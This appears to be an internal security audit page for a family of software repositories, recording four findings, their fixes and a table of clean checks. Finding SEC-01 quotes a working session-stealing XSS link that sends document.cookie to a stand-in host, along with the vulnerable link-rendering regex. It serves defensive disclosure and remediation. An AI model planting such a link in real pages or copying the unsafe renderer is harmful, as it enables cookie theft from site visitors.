---
title: Security posture across the family
status: active
updated: 2026-12-17
audience: maintainers
---

# Security posture across the family

The working set is `.this`, coreforge, vant, memstruct, govstruct and eyestruct. This page records what was measured, what was found, and what is still open. Every finding names a file and a line, so a later reader can re-derive it rather than trust this page.

Method: read the trust boundary of each repo, then probe the surfaces that cross it. Secrets in tree, exec, egress, path handling, supply chain and the fail-closed discipline. Where a probe could be run, it was run, and the output is quoted. A finding with no receipt is a hypothesis and is marked as one.

## What each repo is, in security terms

| repo | what it is | what crosses its boundary | the thing that must not break |
|---|---|---|---|
| `.this` | the record container spec, v3.0.0-rc1 | records, their locations, and secret references | a record never carries a secret, and a blessed state never references `staging` |
| coreforge | the shell every site is stamped from | markdown from the repo and from adopters, rendered to HTML | content is displayed, never executed |
| vant | the memory-first agent OS | model providers, forges, S3, webhooks, MCP, REST, the web door | the memory is not exfiltrated, and the chain fails closed |
| memstruct | the memory standard, frozen at v1 | envelopes and bodies between engines | the envelope is refused, the body is carried |
| govstruct | the controller over a family of repos | member manifests and their renders | the manifest is frozen, the refusal is instant and nameable |
| eyestruct | the eyes, meaning captures through a browser | a browser binary, a URL, and the pixels that come back | the binary is the pinned one, and the target is the one asked for |

The asymmetry that matters: vant and eyestruct both launch things. vant launches agents and connects outward; eyestruct launches a browser binary. coreforge and govstruct render content. `.this` and memstruct define what may be stored. Rendering and launching are the two places where a mistake becomes code execution, so those got the probes.

## Findings

| id | repo | severity | finding | evidence |
|---|---|---|---|---|
| SEC-01 | coreforge | **high** | a markdown link target accepts `javascript:` and renders it as a live `href`, so a docs page becomes stored XSS on every site stamped from the shell | `web/src/components/markdown.js:31` and `templates/site/web/src/components/markdown.js:31` |
| SEC-02 | vant | medium | the egress filter guards one outbound module of twelve | `lib/egress-filter.js`, called only from `lib/embedders/openai.js:61,94` |
| SEC-03 | `.this` and vant | medium | a password in an artifact filename is a leak channel that snapshots make permanent | `SPEC.md` §16.3 |
| SEC-04 | dotthis | low | both action `uses:` in CI float on tags while every sibling pins a SHA | `.github/workflows/test.yml:12,13` |

### SEC-01: the renderer hands markdown a script-capable link

`inline()` escapes the text first and then applies the inline rules, so raw HTML cannot break out. The link rule is the exception, because it writes the target into an attribute:

```js
.replace(/\[([^\]]+)\]\(([^)\s]+)\)/g, '<a href="$2">$1</a>')
```

`esc` escapes `&`, `<`, `>` and `"`, which keeps the payload inside the attribute, but it does not care what the scheme is. Measured against the tree as it stands:

```
"[p](javascript:location='//evil.example')"  =>  <p><a href="javascript:location='//evil.example'">p</a></p>
"[p](javascript:alert%281%29)"               =>  <p><a href="javascript:alert%281%29">p</a></p>
```

A parenthesised payload is truncated at the first `)`, which is why `javascript:alert(1)` looks harmless in a quick test. A paren-free payload is not truncated, and `javascript:location='//evil.example/?'+document.cookie` is paren-free. That is a working session-stealing link on a published page, and the renderer ships twice: once for the shell's own landing and once in `templates/site`, which is what every new repo is stamped from.

Fix: allowlist the scheme. A target with no scheme (relative path, anchor) or one of `http`, `https`, `mailto`, `tel` renders as a link; anything else renders as visible text. Applied to both copies, with six tests, in `tests/markdown-href.test.cjs`. On a tree with dependencies installed the full suite is 589 tests, 586 pass, 0 fail.

The same shape appears wherever markdown reaches HTML. The docs lane is Jekyll, and kramdown passes inline HTML through by default, so a docs page written by a trusted maintainer is trusted input. That is a boundary to state, not a bug to fix.

### SEC-02: one filter, twelve doors

`lib/egress-filter.js` is a careful module. Three modes (`allow`, `redact`, `block`), a pattern table shared with `scripts/scan-leaks.js` and pinned by a test, an entropy pass, placeholder suppression, overlap resolution, redaction spans, depth and node limits. It is the right shape.

It is called in two places, both in the OpenAI embedder. The outbound modules in `lib` are:

```
lib/network.js 4   lib/habitat.js 3   lib/webhooks.js 2   lib/nature.js 2
lib/mcp.js 2       lib/embedders/openai.js 2   lib/connectors/s3.js 2
lib/connectors/entropy.js 2   lib/api.js 2   lib/sandbox.js 1
lib/remote.js 1    lib/qos.js 1
```

The highest-risk of those is `lib/connectors/s3.js`, because a backup carries the whole memory, which is the exact content a redaction control exists to inspect. The honest reading is not that vant is unfiltered everywhere, because several of those modules send requests that carry no user content. It is that the name promises a general egress control and the code delivers a provider-specific one.

This is the finding that belongs to pipestruct. vant has twelve outbound modules because each one grew where it was needed. pipestruct exists to be the one door, with one trace and one receipt per forward. The right fix is not twelve call sites, it is one chokepoint that every module routes through, with the inspector attached to the rendering rather than to the caller. That is a design decision for pipestruct, and it is the strongest argument yet for the project.

### SEC-03: the password in the filename

`SPEC.md` §16.3 is honest about this: a filename that embeds a password, vant's `keystone-p_<password>.svg`, is "a producer's convention for a single-user brain, not a security property, and the spec does not treat it as one."

Honesty is not the same as safety. A filename is copied into git history, directory listings, logs, cloud sync metadata, backup manifests and shell history. A `.this` snapshot is immutable by design, so a password that lands in one cannot be rotated out of it. The spec's own §16 is otherwise strict, so this reads as an exception that survived because it was convenient.

Two options, and they are not exclusive. The producer stops doing it: vant writes the artifact with a random name and keeps the password in the `secretRef` the spec already defines. Or the spec refuses it: a blessed state refuses a record whose artifact filename matches a password shape, with a named code beside `this_secret_in_record`. The second is the family way, because a rule in the spec is a rule the next producer inherits.

### SEC-04: two floating pins

`dotthis/.github/workflows/test.yml` uses `actions/checkout@v4` and `actions/setup-node@v4`. Every sibling pins a 40-hex SHA with the tag in a trailing comment, and eyestruct enforces that mechanically with `lint:pins`. A tag can be retargeted, so a floating ref runs third-party code with the workflow's token. Two lines, and the family canon SHA is already in the siblings.

## Receipts for what is already sound

A posture that only lists problems is a posture that will be distrusted. These were checked and came back clean.

| check | how | result |
|---|---|---|
| committed secrets | scanned all six repos for GitHub tokens, PAT v2, `sk-`, PEM headers, AWS keys and Slack tokens, redacting every match | no live secret. The seven PEM hits are fixtures in `vant/tests/scan-leaks.test.js` and `vant/tests/egress-filter.test.js`, and the one `ghp_` hit is the literal `ghp_ABCDEF...` placeholder in `vant/packs/public/vant-spine/index.mjs:1004` |
| shell injection | `shell: true` across all six | zero uses. `vant/lib/cron.js:995` carries a comment explaining why the string is never handed back to a shell |
| install-time code | lifecycle scripts in every `package.json` | no `preinstall`, `install` or `postinstall` anywhere. Only `prepublishOnly`, which a consumer never runs |
| dependency surface | `dependencies` | coreforge `js-yaml`; vant `gamestruct`, `jsqr`, `qrcode-generator`, `yaml`; eyestruct `puppeteer-core`; govstruct and memstruct none |
| action pinning | `uses:` refs | coreforge 0 floating of 13, vant 0 of 56, govstruct 0 of 15, eyestruct 0 of 14, memstruct 0 of 11, dotthis 2 of 2 |
| browser exec | `lib/engine.js` `findExec` | `existsSync`, then `isFile`, then `accessSync(X_OK)`, and a checksummed bundle is preferred over the machine's cache. A directory or a non-executable is a named refusal, not a launcher error |
| container posture | `vant/docker-compose.hardened.yml` | `read_only: true`, `cap_drop: [ALL]`, `no-new-privileges:true` on both services, with the reasoning written beside each |
| intake discipline | `vant/SECURITY.md` and `scripts/ack-clock.js` | a tracking id per report, an acknowledgement clock in business days, and exit 2 when nothing was measured, because a missing ledger is never a pass |
| local state | `dotthis/.gitignore` | `.this/local/` is ignored, so the state the spec says never leaves the machine is not committed by default |

## The order of work

1. **coreforge SEC-01.** Fixed and green locally with six tests. It is the only high, it is a two-file change, and it ships to every repo stamped after it.
2. **dotthis SEC-04.** Two lines to a SHA. Mechanical, and the family already agrees on the rule.
3. **pipestruct as the egress chokepoint.** SEC-02 is not twelve patches. It is the reason this repo exists. Build the inspector as a rendering property, so a forward cannot reach a transport without passing it, and the trace records the verdict.
4. **`.this` SEC-03.** Producer-side change in vant, then a spec refusal so the next producer inherits the rule.
5. **The rest of vant.** Twelve outbound modules, one at a time, each with the question "does this payload carry user content" answered in the code rather than in a review comment.

## What this page is not

It is not a penetration test. Nothing here was fuzzed, nothing was attacked from outside, and no dependency was audited for a known CVE. It is a reading of the surfaces where a family of repos meets untrusted input, with the two that could be proven proven. The next reader should treat the clean rows as "not found by these probes", not as "not there".
